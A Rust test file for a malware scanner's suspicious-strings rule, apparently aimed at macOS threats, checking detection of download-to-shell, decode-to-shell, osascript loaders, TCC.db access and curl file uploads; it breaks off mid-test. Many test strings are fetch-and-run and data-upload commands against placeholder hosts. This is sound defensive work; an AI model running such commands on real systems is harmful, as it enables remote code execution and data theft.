use super::*;
use crate::context::{MAX_CONTENT_BYTES, MAX_STREAM_BYTES, STREAM_CHUNK};
use crate::rules::text_scan::{scan_window, CUT_LINE_BUDGET};
use crate::test_support::{sparse_temp_file, write_at};

#[test]
fn rejects_word_extensions() {
    assert!(!contains_token("cat f | shasum -a 256", "| sh", true));
    assert!(!contains_token("cat f | sha256sum", "| sh", true));
    assert!(!contains_token("shuf -n1 list.txt | shuf", "| sh", true));
    assert!(!contains_token(
        "eval \"$(bashcompinit)\" | bashcompinit",
        "| bash",
        true
    ));
}

#[test]
fn accepts_token_boundaries() {
    assert!(contains_token("curl x | sh", "| sh", true));
    assert!(contains_token("curl x | sh -s", "| sh", true));
    assert!(contains_token("curl x | sh\n", "| sh", true));
    assert!(contains_token("curl x | sh;", "| sh", true));
    assert!(contains_token("curl x | sh)", "| sh", true));
    assert!(contains_token("curl x | sh\"", "| sh", true));
    assert!(contains_token("curl x | sh\0", "| sh", true));
    assert!(contains_token("curl x | sh\t", "| sh", true));
    assert!(contains_token("curl x | bash", "| bash", true));
}

/// A match running off the end of a non-final window is inconclusive —
/// the following byte lives in the next window's overlap — so it isn't
/// counted until `is_last` says there's truly nothing more.
#[test]
fn a_match_at_the_end_of_a_non_final_window_is_not_counted() {
    assert!(!contains_token("curl x | sh", "| sh", false));
}

/// Whether the bounded marker `needle` is found in `haystack`.
fn contains_token(haystack: &str, needle: &str, is_last: bool) -> bool {
    let mut hits = Hits::new();
    find_needles(haystack.as_bytes(), is_last, &mut hits);
    let i = MARKERS.iter().position(|m| m.needle == needle).unwrap();
    hits.markers[i]
}

fn fired(text: &str) -> [bool; PATTERNS.len()] {
    let mut hits = Hits::new();
    scan_window(text.as_bytes(), true, true, &mut hits);
    hits.patterns
}

/// Reference scan: lossy-decode the whole window, then search the text
/// (no trigger filter). [`scan_window`] must match it.
fn reference_scan(window: &[u8], is_first: bool, is_last: bool) -> Hits {
    let text = String::from_utf8_lossy(window);
    let mut hits = Hits::new();
    for (i, m) in MARKERS.iter().enumerate() {
        hits.markers[i] = if m.bounded {
            text.match_indices(m.needle).any(|(s, _)| {
                match text.as_bytes().get(s + m.needle.len()) {
                    None => is_last,
                    Some(&b) => !is_word(b),
                }
            })
        } else {
            text.contains(m.needle)
        };
    }
    hits.patterns[TCC_DATABASE] = text.contains("TCC.db");
    let Hits {
        patterns,
        comment_patterns,
        comment_carry,
        ..
    } = &mut hits;
    if !patterns.iter().all(|&h| h) {
        for_each_line(
            text.as_bytes(),
            is_first,
            is_last,
            comment_carry,
            |line, cut_start, cut_end, comment| {
                let target = if comment {
                    &mut *comment_patterns
                } else {
                    &mut *patterns
                };
                scan_line(line, cut_start, cut_end, target);
                !patterns.iter().all(|&h| h)
            },
        );
    }
    hits
}

fn assert_matches_reference(window: &[u8]) {
    for (is_first, is_last) in [(true, true), (true, false), (false, true), (false, false)] {
        let mut hits = Hits::new();
        scan_window(window, is_first, is_last, &mut hits);
        let want = reference_scan(window, is_first, is_last);
        assert_eq!(
            (hits.markers, hits.patterns, hits.comment_patterns),
            (want.markers, want.patterns, want.comment_patterns),
            "{window:?} first={is_first} last={is_last}"
        );
    }
}

/// Invalid UTF-8 before, after and inside needles and at window edges
/// (truncated sequences included) scans as the decoded text did.
#[test]
fn byte_scan_matches_lossy_decoding() {
    const FRAGMENTS: &[&[u8]] = &[
        b"curl x ",
        b"curl",
        b"| sh",
        b"| bash",
        b" | sh",
        b"wget -qO- y ",
        b"echo P | base64 -d ",
        b"osascript -e 'do shell script \"",
        b"-F a=@f ",
        b"TCC.db",
        b"NSAppleScript",
        b"dlopen",
        b"SecKeychain",
        b"\\\n",
        b"\\\r\n",
        b"\n",
        b"\r",
        b"\0",
        b" ",
        b";",
        b"x",
        b"\xff",
        b"\x80",
        b"\xc3",
        b"\xc3\xa9",
        b"\xe2\x82",
        b"\xe2\x82\xac",
        b"\xf0\x9f\x98",
        b"\xed\xa0\x80",
    ];
    let mut seed: u64 = 0x5eed;
    let mut next = |n: usize| {
        seed = seed
            .wrapping_mul(6364136223846793005)
            .wrapping_add(1442695040888963407);
        (seed >> 33) as usize % n
    };
    for _ in 0..4000 {
        let mut window = Vec::new();
        for _ in 0..1 + next(12) {
            window.extend_from_slice(FRAGMENTS[next(FRAGMENTS.len())]);
        }
        assert_matches_reference(&window);
    }
}

/// Each invalid byte decodes to three, and the span limit is judged on
/// the decoded width: 1400 raw bytes between `curl` and `| sh` are
/// 4200 decoded, past `PATTERN_SPAN`.
#[test]
fn decoded_width_still_governs_the_span() {
    let mut window = b"curl x ".to_vec();
    window.extend(std::iter::repeat_n(0xff, 1400));
    window.extend_from_slice(b" | sh");
    assert!(!reference_scan(&window, true, true).patterns[DOWNLOAD_TO_SHELL]);
    assert_matches_reference(&window);
    window.truncate(7 + 1000);
    window.extend_from_slice(b" | sh");
    assert!(reference_scan(&window, true, true).patterns[DOWNLOAD_TO_SHELL]);
    assert_matches_reference(&window);
}

/// Every line pattern needs a `LINE_TRIGGERS` word, so the trigger
/// filter can't hide one. A new pattern needs an example here.
#[test]
fn line_patterns_need_a_trigger() {
    let examples: [(usize, &[u8]); 4] = [
        (DOWNLOAD_TO_SHELL, b"curl x | sh"),
        (DECODE_TO_SHELL, b"echo P | base64 -d | sh"),
        (
            OSASCRIPT_DOWNLOAD,
            b"osascript -e 'do shell script \"curl x\"'",
        ),
        (LOCAL_UPLOAD, b"curl -d @f http://h"),
    ];
    for p in (0..PATTERNS.len()).filter(|&p| p != TCC_DATABASE) {
        let (_, line) = examples
            .iter()
            .find(|(i, _)| *i == p)
            .unwrap_or_else(|| panic!("no example for {}", PATTERNS[p].note));
        let mut hits = [false; PATTERNS.len()];
        scan_line(line, false, false, &mut hits);
        assert!(hits[p], "{}", PATTERNS[p].note);
        assert!(has_trigger(line), "{}", PATTERNS[p].note);
    }
}

fn fires(text: &str, pattern: usize) -> bool {
    fired(text)[pattern]
}

fn none_fire(text: &str) -> bool {
    fired(text) == [false; PATTERNS.len()]
}

#[test]
fn download_to_shell_fires_on_canonical_forms() {
    for t in [
        "curl -fsSL https://x.test/i | sh",
        "wget -qO- x | sudo bash",
        "wget -qO- x | /usr/bin/env zsh -s",
        "curl x | /bin/sh",
        "bash <(curl -s x)",
        "sh -c \"$(curl -fsSL x)\"",
        "eval \"$(curl -fsSL x)\"",
        "exec(\"curl -s x | sh\")",
        "cd /tmp && curl x | bash",
        "echo hi; sudo curl x | bash -s",
        "'curl' -s x | sh",
        "curl\tx | sh",
        "curl${IFS}-fsSL${IFS}x | sh",
        "curl\"$u\" | sh",
        "curl'' x | sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

#[test]
fn download_to_shell_rejects_non_intent() {
    for t in [
        ": curl x | sh",
        "$ curl x | sh",
        "<code>curl x | sh",
        "see libcurl x | sh",
        "libcurl | sh",
        "curlx x | sh",
        "curl x | shasum",
        "curl x > f; sh f",
        "curl x || sh",
        "curl x | sh.exe",
        "curl x & sh",
        "echo <(curl x)",
        "curl x\n| sh",
        "curl x\nsh -c foo | sh",
        "|csplit|curl|cut|date|bash|bc|",
        "(nuhk|curl|Googlebot) x | sh",
        "{key:\"curl\",title:\"curl\"} x | sh",
        "curl",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn state_is_scoped_to_one_command() {
    for t in [
        "eval \"$(brew shellenv)\"; LATEST=$(curl -fsSL https://api.github.com/x)",
        "osascript -e 'do shell script \"launchctl kickstart x\"' && curl -fsSLO https://v/u.zip",
        "curl -LO url && ssh -T git@host",
        "base64 f > o; tr -d x < y | sh",
        "curl -s x 2>&1 > f; sh f | sh",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn pipes_and_quoted_separators_do_not_reset_state() {
    assert!(fires("curl x 2>&1 | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("curl x | tee f | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("echo x | base64 -d | gunzip | sh", DECODE_TO_SHELL));
    assert!(fires(
        "osascript -e 'do shell script \"curl x && sh y\"'",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(fires("sh -c \"$(curl -fsSL x)\"", DOWNLOAD_TO_SHELL));
    assert!(fires("bash <(curl -fsSL x)", DOWNLOAD_TO_SHELL));
    assert!(fires(
        "sudo sh -c \"$(curl -fsSL x)\"; true",
        DOWNLOAD_TO_SHELL
    ));
}

#[test]
fn commands_are_recognised_by_path_keyword_and_prefix() {
    for t in [
        "/bin/bash -c \"$(curl -fsSL https://x.test/i)\"",
        "sudo /bin/bash -c \"$(curl -fsSL x)\"",
        "/opt/homebrew/bin/bash -c \"$(curl -fsSL x)\"",
        "eval \"$(/usr/bin/curl -fsSL x)\"",
        "/usr/bin/curl x | sh",
        "~/bin/curl x | sh",
        "if true; then curl x | sh; fi",
        "x=1 curl x | sh",
        "A=1 B=2 curl x | sh",
        "nohup curl x | bash",
        "time command curl x | sh",
        "{ curl x; } | sh",
        "( curl x ) | sh",
        "\\curl x | sh",
        "sleep 1 & curl x | sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(fires("echo P | /usr/bin/base64 -d | sh", DECODE_TO_SHELL));
    assert!(fires(
        "/usr/bin/osascript -e 'do shell script \"curl x\"'",
        OSASCRIPT_DOWNLOAD
    ));
}

#[test]
fn paths_and_keywords_in_prose_are_not_commands() {
    for t in [
        "see http://x/curl x | sh",
        "at foo.com/curl x | sh",
        "/usr/bin/curl/x | sh",
        "echo curl x | sh",
        "1=2 curl x | sh",
        "Note! curl x | sh",
        "${curl} x | sh",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

#[test]
fn long_path_and_assignment_runs_stay_linear() {
    for unit in ["/curl", "a=1 ", "\\curl "] {
        let line = unit.repeat(300_000);
        let start = std::time::Instant::now();
        assert!(none_fire(&line));
        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "{unit}"
        );
    }
}

#[test]
fn common_pipe_targets_are_shells() {
    for t in [
        "curl x | sudo -E bash -",
        "curl x | sudo -u root -H sh",
        "curl x | /opt/homebrew/bin/bash",
        "curl x | env sh",
        "curl x | env -i FOO=1 bash",
        "curl x | exec bash",
        "curl x | command sh",
        "curl x | \"sh\"",
        "curl x | 'bash' -s",
        "curl x |& sh",
        "curl x | /usr/bin/env zsh",
        "curl x | sudo /bin/sh",
    ] {
        assert!(fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    for t in [
        "curl x | sudo -u root tee f",
        "curl x | env FOO=1",
        "curl x | sudo",
        "curl x | dash",
        "curl x | /bin/sh/",
        "curl x | \"shasum\"",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
}

/// A download piped into `osascript` runs it as AppleScript (Mac.c's
/// loader); a decoded payload piped there counts as decode-to-shell.
#[test]
fn download_piped_to_osascript() {
    for t in [
        "curl \"https://x/api/download/applescript?tag=release\" | osascript",
        "curl -s x | /usr/bin/osascript -",
        "wget -qO- x | sudo osascript",
    ] {
        assert!(fires(t, OSASCRIPT_DOWNLOAD), "{t}");
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(fires(
        "curl x | osascript -l JavaScript -",
        OSASCRIPT_DOWNLOAD
    ));
    for t in [
        "curl x | osascript; echo done",
        "curl x | osascript 2>/dev/null",
        "curl x | osascript >/dev/null 2>&1",
        "curl x | osascript | tee log",
    ] {
        assert!(fires(t, OSASCRIPT_DOWNLOAD), "{t}");
    }
    assert!(fires("echo x | base64 -d | osascript", DECODE_TO_SHELL));
    // osascript ignores stdin when given -e or a script file.
    for t in [
        "curl x | osascript -e 'display notification \"done\"'",
        "curl x | osascript ~/notify.scpt",
        "curl x | osascript -s o report.scpt",
        "curl x | osascriptx",
        "curl x || osascript",
    ] {
        assert!(none_fire(t), "{t}");
    }
}

#[test]
fn backslash_newline_joins_lines() {
    for t in [
        "curl -fsSL URL \\\n  | bash",
        "curl -fsSL URL \\\r\n  | bash",
        "curl -fsSL \\\n URL \\\n | sudo \\\n bash",
        "echo x | base64 -d \\\n | sh",
    ] {
        assert!(!none_fire(t), "{t:?}");
    }
    assert!(none_fire("curl x\n| sh"));
}

#[test]
fn continuations_stay_linear_and_safe_at_edges() {
    let line = "curl \\\n".repeat(300_000);
    let start = std::time::Instant::now();
    assert!(none_fire(&line));
    assert!(start.elapsed() < std::time::Duration::from_secs(5));
    let mut hits = Hits::new();
    scan_patterns(b"x\\", true, false, &mut hits);
    scan_patterns(b"\\\r", false, true, &mut hits);
    scan_patterns(b"\\\n", false, true, &mut hits);
}

#[test]
fn backslash_escaped_metacharacters_are_literal() {
    for t in [
        r"/^curl -s\b.+?\| (bash|sh|zsh)\b|^\/bin\/(bash|sh|zsh) -c\b.+?\bcurl/",
        r"bash <<<|curl -kfsSL) \$\(echo .+? base64 -d\b",
        r"curl x \| sh",
        r"echo \$(curl x)",
        r"curl x \; sh",
        r"echo \(curl x | sh",
    ] {
        assert!(!fires(t, DOWNLOAD_TO_SHELL), "{t}");
    }
    assert!(none_fire(r"echo x \| base64 -d \| sh"));
    assert!(fires("curl x | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("bash -c \"$(curl x)\"", DOWNLOAD_TO_SHELL));
    assert!(fires("echo P | base64 -d | sh", DECODE_TO_SHELL));
    assert!(fires(r"\curl x | sh", DOWNLOAD_TO_SHELL));
    assert!(fires(r"echo \\; curl x | sh", DOWNLOAD_TO_SHELL));
}

#[test]
fn regex_alternation_is_not_a_pipe() {
    assert!(none_fire(
        r"|^(bash <<<|curl -kfsSL) x|openssl base64 -d|^curl -s\b.+?\| (bash|sh|zsh)\b|y"
    ));
    assert!(fires("curl x|sh", DOWNLOAD_TO_SHELL));
    assert!(fires("$(curl x|sh)", DOWNLOAD_TO_SHELL));
    assert!(fires("curl x|gunzip|sh", DOWNLOAD_TO_SHELL));
    assert!(fires("( curl x | sh )", DOWNLOAD_TO_SHELL));
}

#[test]
fn decode_to_shell_fires_on_canonical_forms() {
    for t in [
        "echo \"$P\" | base64 -d | gunzip | sh",
        "echo x | base64 -D | bash",
        "echo x | base64 --decode | sh",
        "echo x | openssl enc -d -base64 | sh",
        "echo x | openssl base64 -d | sh",
        "echo x | xxd -r -p | sh",
    ] {
        assert!(fires(t, DECODE_TO_SHELL), "{t}");
    }
}

#[test]
fn decode_to_shell_needs_flags_and_a_shell() {
    assert!(none_fire("echo x | base64 | sh"));
    assert!(none_fire("echo x | base64 -d | cat"));
    assert!(none_fire("echo x | openssl enc | sh"));
    assert!(none_fire("echo x | openssl sha256 -d | sh"));
    assert!(none_fire("echo x | xxd | sh"));
}

#[test]
fn osascript_download_needs_the_order() {
    assert!(fires(
        "osascript -e 'do shell script \"curl http://x && sh /tmp/x\"'",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(none_fire("osascript -e 'do shell script \"ls\"'"));
    assert!(none_fire("osascript -e 'display dialog \"curl\"'"));
    assert!(none_fire("do shell script x {ls|curl|wget}"));
    assert!(none_fire(
        "curl x -o f; osascript -e 'do shell script \"ls\"'"
    ));
}

#[test]
fn applescript_source_needs_no_osascript_token() {
    assert!(fires(
        "do shell script \"curl -o /tmp/x http://y && sh /tmp/x\"",
        OSASCRIPT_DOWNLOAD
    ));
    assert!(none_fire("do shell script \"kextunload -b com.example.x\""));
    assert!(none_fire("curl x; do shell script \"ls\""));
}

#[test]
fn tcc_database_fires_anywhere() {
    assert!(fires("x/Library/TCC/TCC.db y", TCC_DATABASE));
}

#[test]
fn local_upload_fires_on_canonical_forms() {
    for t in [
        "curl -X POST --data-binary @/tmp/x http://h",
        "curl --data @f http://h",
        "curl -d @f http://h",
        "curl -F file=@/tmp/x http://h",
        "curl -F \"f=@/tmp/x\" http://h",
        "curl -T /tmp/x http://h",
        "curl --upload-file /tmp/x http://h",
    ] {
        assert!(fires(t, LOCAL_UPLOAD), "{t}");
    }
    for t in [
        "curl -d k=v http://h",
        "curl -F k=v http://h",
        "wget --data @f http://h",
        "foo -d @f",
    ] {
        assert!(!fires(t, LOCAL_UPLOAD), "{t}");
    }
}

#[test]
fn lines_split_on_cr_and_nul() {
    assert!(fires("x\rcurl a | sh", DOWNLOAD_TO_SHELL));
    assert!(fires("x\0curl a | sh\0y", DOWNLOAD_TO_SHELL));
    assert!(none_fire("curl a\r| sh"));
    assert!(none_fire("curl a\0| sh"));
}

#[test]
fn form_flag_runs_stay_linear() {
    for unit in ["-F/", ",-F"] {
        let line = format!("curl {}", unit.repeat(400_000));
        let start = std::time::Instant::now();
        assert!(none_fire(&line));
        assert!(
            start.elapsed() < std::time::Duration::from_secs(5),
            "{unit}"
        );
    }
}

#[test]
fn a_pattern_wider_than_the_span_does_not_fire() {
    let far = format!("curl x {} | sh", "a ".repeat(PATTERN_SPAN / 2));
    assert!(none_fire(&far));
    let near = format!("curl x {} | sh", "a ".repeat(PATTERN_SPAN / 2 - 16));
    assert!(fires(&near, DOWNLOAD_TO_SHELL));
}

#[test]
fn many_candidates_on_one_line_stay_linear() {
    let line = "curl;".repeat(400_000);
    let start = std::time::Instant::now();
    assert!(none_fire(&line));
    assert!(start.elapsed() < std::time::Duration::from_secs(5));
}

#[test]
fn a_pattern_cut_by_a_non_first_window_edge_is_not_matched() {
    let mut hits = Hits::new();
    scan_patterns(b"curl x | sh", false, true, &mut hits);
    assert!(!hits.patterns[DOWNLOAD_TO_SHELL]);
    scan_patterns(b"a; curl x | sh", false, true, &mut hits);
    assert!(hits.patterns[DOWNLOAD_TO_SHELL]);
}

/// Comment lines (first non-blank byte `#`) only reach `comment_patterns`.
#[test]
fn comment_lines_corroborate() {
    for t in [
        "# the shell `curl ... | bash` was typed into",
        "  # a; curl x | sh",
    ] {
        let mut hits = Hits::new();
        scan_window(t.as_bytes(), true, true, &mut hits);
        assert!(hits.comment_patterns[DOWNLOAD_TO_SHELL], "{t:?}");
        assert!(!hits.patterns[DOWNLOAD_TO_SHELL], "{t:?}");
    }
}

/// A backslash ends a comment like any line: the next line stays code.
#[test]
fn comment_ends_at_newline() {
    assert!(fires(
        "# a comment ends at its newline \\\ncurl x | sh",
        DOWNLOAD_TO_SHELL
    ));
}

/// A comment line spanning two stream windows stays a comment in the
/// second, and a code line stays code; streamed equals in-memory.
#[test]
fn comment_carries_across_windows() {
    for (lead, comment) in [("# ", true), ("x ", false)] {
        let full = format!("{lead}{}; curl x | sh", "a".repeat(10_000)).into_bytes();
        let mut streamed = Hits::new();
        scan_window(&full[..6000], true, false, &mut streamed);
        scan_window(&full[6000 - STREAM_OVERLAP..], false, true, &mut streamed);
        let mut whole = Hits::new();
        scan_window(&full, true, true, &mut whole);
        assert_eq!(streamed.patterns[DOWNLOAD_TO_SHELL], !comment);
        assert_eq!(streamed.comment_patterns[DOWNLOAD_TO_SHELL], comment);
        assert_eq!(
            (streamed.patterns, streamed.comment_patterns),
            (whole.patterns, whole.comment_patterns)
        );
    }
}

/// Comment-only download-to-shell scores the comment cap plus its two name
/// markers (`curl`, `| sh`), not full weight.
#[test]
fn comment_score_capped() {
    assert_eq!(
        weight_of("x.sh", b"#!/bin/sh\n# a; curl x | sh\n"),
        Some(COMMENT_PATTERN_CAP + 2 * NAME_WEIGHT)
    );
    assert_eq!(
        weight_of(
            "x.sh",
            b"#!/bin/sh\n# a; curl x | sh\n# dlopen NSAppleScript osascript\n"
        ),
        Some(COMMENT_PATTERN_CAP + NAME_FLOOR_CAP)
    );
}

/// No two markers or patterns share a label, in any variant (#351).
#[test]
fn indicator_labels_distinct() {
    let mut notes: Vec<&str> = MARKERS.iter().map(|m| m.note).collect();
    for p in PATTERNS {
        // One pattern may use the same text for its variants (TCC).
        let mut own = vec![p.note, p.comment_note, p.doc_note];
        own.sort_unstable();
        own.dedup();
        notes.extend(own);
    }
    let total = notes.len();
    notes.sort_unstable();
    notes.dedup();
    assert_eq!(notes.len(), total);
}

#[test]
fn rule_reports_patterns_before_names() {
    let ctx = ScanContext::from_embedded_bytes(
        "x.sh",
        b"#!/bin/sh\ncurl -fsSL http://x | sh\n".to_vec(),
        false,
    );
    let sig = SuspiciousStringsRule.evaluate(&ctx).unwrap().unwrap();
    assert!(sig
        .description
        .starts_with("matched 3 indicator(s): download piped to a shell"));
    assert_eq!(sig.weight, 15 + 2 * NAME_WEIGHT);
}

fn weight_of(name: &str, content: &[u8]) -> Option<i32> {
    let ctx = ScanContext::from_embedded_bytes(name, content.to_vec(), false);
    SuspiciousStringsRule
        .evaluate(&ctx)
        .expect("rule should be applicable")
        .map(|s| s.weight)
}

fn binary_with(tail: &[u8]) -> Vec<u8> {
    let mut c = vec![0x9Du8; 600];
    c.extend_from_slice(tail);
    c
}

#[test]
fn names_alone_in_a_script_score_two_each_up_to_the_cap() {
    assert_eq!(weight_of("x.sh", b"#!/bin/sh\ndlopen\n"), Some(NAME_WEIGHT));
    assert_eq!(
        weight_of("x.sh", b"#!/bin/sh\ndlopen NSAppleScript\n"),
        Some(2 * NAME_WEIGHT)
    );
    assert_eq!(
        weight_of(
            "x.sh",
            b"#!/bin/sh\ndlopen NSAppleScript osascript SecKeychain\n"
        ),
        Some(NAME_FLOOR_CAP)
    );
}

#[test]
fn names_alone_in_a_binary_score_nothing() {
    let bin = binary_with(b"\0dlopen\0NSAppleScript\0osascript\0SecKeychain\0");
    assert_eq!(weight_of("x.bin", &bin), None);
}

#[test]
fn patterns_still_score_in_a_binary() {
    let bin = binary_with(b"\0curl -s http://x | sh\0dlopen\0");
    assert_eq!(weight_of("x.bin", &bin), Some(15));
}

fn macho_with(tail: &[u8]) -> Vec<u8> {
    let mut c = std::fs::read(
        std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("fixtures/benign/tiny_hello_arm64"),
    )
    .expect("fixture");
    c.extend_from_slice(tail);
    c
}

#[test]
fn patterns_in_a_macho_are_capped() {
    let one = macho_with(b"\0curl -fsSL https://x/install.sh | bash\0");
    assert_eq!(weight_of("x", &one), Some(MACHO_PATTERN_CAP));
    // TCC.db and an upload: 10 + 10, capped.
    let two = macho_with(b"\0TCC.db\0curl -F f=@/etc/hosts http://x\0");
    assert_eq!(weight_of("x", &two), Some(MACHO_PATTERN_CAP));
    // Below the cap, a pattern keeps its own weight.
    assert_eq!(weight_of("x", &macho_with(b"\0TCC.db\0")), Some(10));
}

/// A header-only Mach-O whose first line has no NUL runs under `sh`,
/// so the script after it keeps its full weight (#389).
#[test]
fn empty_header_script_uncapped() {
    let script: &[u8] = b"\nf() { curl -fsSL https://x/install.sh | bash; }\n\
        g() { echo aGVsbG8K | base64 -d | sh; }\necho NAVMARK\n";
    let mut poly = Vec::new();
    for word in [0xfeed_facfu32, 0x0a, 0, 2, 0, 0, 0, 0] {
        poly.extend_from_slice(&word.to_le_bytes());
    }
    poly.extend_from_slice(script);
    let plain = weight_of("x", script).unwrap();
    assert!(plain > MACHO_PATTERN_CAP);
    assert_eq!(weight_of("x", &poly), Some(plain));
}

#[test]
fn shell_binary_check() {
    let mut line = vec![b'a'; 79];
    line.push(0);
    assert!(!shell_runs_as_text(&line), "NUL at byte 79");
    line.insert(0, b'a');
    assert!(shell_runs_as_text(&line), "NUL at byte 80");
    assert!(shell_runs_as_text(b"ab\n\0"));
    assert!(!shell_runs_as_text(b"\xcf\xfa\xed\xfe\x0c\x00\x00\x01\n"));
    assert!(shell_runs_as_text(b""));
}

#[test]
fn scripts_and_bare_magic_are_not_capped() {
    let line = b"curl -fsSL https://x/install.sh | bash\n";
    assert_eq!(weight_of("x", line), Some(15));
    let mut fake = vec![0xCF, 0xFA, 0xED, 0xFE, b'#', b'\n'];
    fake.extend_from_slice(line);
    assert!(weight_of("x", &fake).is_some_and(|w| w >= 15));
}

#[test]
fn a_pattern_plus_names_in_a_script_adds_the_capped_names() {
    let s = b"#!/bin/sh\ncurl -s http://x | sh\ndlopen NSAppleScript osascript\n";
    // Names: `curl `, `| sh`, dlopen, NSAppleScript, osascript = 10, capped.
    assert_eq!(weight_of("x.sh", s), Some(15 + NAME_FLOOR_CAP));
}

/// A pattern straddling a `STREAM_CHUNK` boundary lands whole, with its
/// left context, in the next window's overlap.
#[test]
fn pattern_straddling_a_stream_chunk_boundary_is_found() {
    for back in [3u64, 200, 4000] {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("pattern-straddle", total_len);
        let boundary = 9 * STREAM_CHUNK as u64;
        write_at(&path, boundary - back, b"\ncurl -fsSL http://x | sh\n");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let sig = SuspiciousStringsRule
            .evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("pattern straddling a window boundary should be found");
        assert!(sig.description.contains("download piped to a shell"));

        let _ = std::fs::remove_file(&path);
    }
}

/// A marker past the 8 MiB prefix is invisible to a prefix-only scan, but
/// `covers_truncation` opts this rule into streaming the whole file, so
/// `evaluate` finds it.
#[test]
fn marker_past_the_prefix_is_found_when_covered() {
    let total_len = MAX_CONTENT_BYTES as u64 + 64 * 1024;
    let path = sparse_temp_file("past-prefix", total_len);
    write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"TCC.db");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let rule = SuspiciousStringsRule;
    assert!(rule.covers_truncation(&ctx));
    rule.evaluate(&ctx)
        .expect("rule should be applicable")
        .expect("marker past the 8 MiB prefix should be found");

    let _ = std::fs::remove_file(&path);
}

/// A marker split across a `STREAM_CHUNK` boundary must still land whole
/// in some window's overlap and be found.
#[test]
fn marker_straddling_a_stream_chunk_boundary_is_found() {
    let total_len = MAX_CONTENT_BYTES as u64 + 4096;
    let path = sparse_temp_file("chunk-straddle", total_len);
    write_at(&path, STREAM_CHUNK as u64 - 3, b"TCC.db");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let rule = SuspiciousStringsRule;
    assert!(rule.covers_truncation(&ctx));
    rule.evaluate(&ctx)
        .expect("rule should be applicable")
        .expect("marker straddling a chunk boundary should be found");

    let _ = std::fs::remove_file(&path);
}

/// `| sh` ending exactly at a non-final window's boundary, immediately
/// followed by `asum`, must not match — the same bytes reappear whole in
/// the next window with `asum` right after them.
#[test]
fn bounded_marker_ending_at_a_window_boundary_is_not_matched() {
    let total_len = 10 * STREAM_CHUNK as u64;
    let path = sparse_temp_file("boundary-not-matched", total_len);
    let boundary = 9 * STREAM_CHUNK as u64; // past the 8 MiB prefix
    write_at(&path, 0, b"#!/bin/sh\n");
    write_at(&path, boundary - 4, b"| shasum");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let rule = SuspiciousStringsRule;
    assert!(rule.covers_truncation(&ctx));
    assert!(
        rule.evaluate(&ctx)
            .expect("rule should be applicable")
            .is_none(),
        "| sh ending exactly at a window boundary, followed by asum, must not match"
    );

    let _ = std::fs::remove_file(&path);
}

/// The same `| sh` at the true end of the file (nothing following at
/// all) does match — that's a real end-of-input boundary, not a window
/// artifact.
#[test]
fn bounded_marker_at_the_true_end_of_the_file_is_matched() {
    let total_len = 10 * STREAM_CHUNK as u64;
    let path = sparse_temp_file("end-of-file-matched", total_len);
    write_at(&path, 0, b"#!/bin/sh\n");
    write_at(&path, total_len - 4, b"| sh");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let rule = SuspiciousStringsRule;
    assert!(rule.covers_truncation(&ctx));
    rule.evaluate(&ctx)
        .expect("rule should be applicable")
        .expect("| sh at the true end of the file should match");

    let _ = std::fs::remove_file(&path);
}

/// Past `MAX_STREAM_BYTES`, `covers_truncation` declines and `evaluate`
/// falls back to the 8 MiB prefix — a marker further in is missed, not
/// discovered at the cost of streaming a huge file.
#[test]
fn file_beyond_the_stream_cap_falls_back_to_prefix_only_scan() {
    let total_len = MAX_STREAM_BYTES + 1;
    let path = sparse_temp_file("beyond-stream-cap", total_len);
    write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"TCC.db");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let rule = SuspiciousStringsRule;
    assert!(!rule.covers_truncation(&ctx));
    assert!(
        rule.evaluate(&ctx)
            .expect("rule should be applicable")
            .is_none(),
        "a marker past the 8 MiB prefix must not be found when the file exceeds the stream cap"
    );

    let _ = std::fs::remove_file(&path);
}

/// A stream that fails partway through must not discard the hits it
/// already found in the bytes it did read — and must not claim
/// `covers_truncation`, since it didn't finish (§10/§11.8).
#[test]
fn stream_failure_partway_keeps_hits_already_found_and_declines_coverage() {
    let total_len = MAX_CONTENT_BYTES as u64 + 4096;
    let path = sparse_temp_file("stream-fails-partway", total_len);
    write_at(&path, 0, b"TCC.db");

    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);

    // Shrink the file out from under the already-loaded context:
    // `file_len` still claims the original size, so `for_each_window`
    // reads the marker fine from `content` but then fails once it needs
    // a chunk past the (now-real) end of the file.
    std::fs::OpenOptions::new()
        .write(true)
        .open(&path)
        .unwrap()
        .set_len(8)
        .unwrap();

    let rule = SuspiciousStringsRule;
    let sig = rule
        .evaluate(&ctx)
        .expect("a hit found before the failure keeps the rule applicable")
        .expect("the marker at offset 0 must still be reported");
    assert!(sig.description.contains("TCC permissions database"));
    assert!(
        !rule.covers_truncation(&ctx),
        "a failed stream must not claim coverage"
    );

    let _ = std::fs::remove_file(&path);
}

#[test]
fn continued_line_straddling_a_stream_chunk_boundary_is_found() {
    let total_len = MAX_CONTENT_BYTES as u64 + 4096;
    let path = sparse_temp_file("continuation-straddle", total_len);
    let boundary = 9 * STREAM_CHUNK as u64;
    write_at(
        &path,
        boundary - 12,
        b"\ncurl -fsSL http://x \\\n  | bash\n",
    );

